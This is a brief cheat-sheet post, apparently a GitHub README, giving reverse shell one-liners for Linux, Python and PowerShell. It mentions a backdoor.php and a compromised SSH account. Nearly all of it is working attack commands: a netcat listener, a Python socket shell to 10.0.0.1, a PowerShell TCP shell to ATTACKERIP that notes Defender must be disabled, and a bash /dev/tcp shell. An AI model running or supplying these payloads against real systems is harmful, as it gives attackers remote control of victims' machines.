## Reverse Shell for Windows, Linux, and Python

A reverse shell is a valuable tool for gaining access to a target, allowing you to have a shell connection to execute and try commands. I used Weevely, a simple backdoor.php on a insecure ftp server, and I used a compromised ssh account. 

There are a few different commands t0 use based on your target platform, 

NOTE: These commands assume you are attacking with a linux system

Command for receiving Shell:

```nc -nlvp port```

![image](https://user-images.githubusercontent.com/70958837/227789147-54c6142b-41ec-48de-afa7-5453b766b6d6.png)

Command's, to be run from the target, to gain shell:

Python: 

```python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'```

![image](https://user-images.githubusercontent.com/70958837/227789224-804731fb-4948-4776-ac8b-f20674cbfab7.png)


Powershell:

Note: requires windows defender to be disabled

```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```

![image](https://user-images.githubusercontent.com/70958837/227789329-58522eb3-0120-407f-b386-af529d6ec40a.png)

Linux:

```/bin/bash -i >& /dev/tcp/ATTACKERIP/ATTACKERPORT 0>&1```

![image](https://user-images.githubusercontent.com/70958837/227789472-100101f6-f845-4126-8b65-275792605975.png)

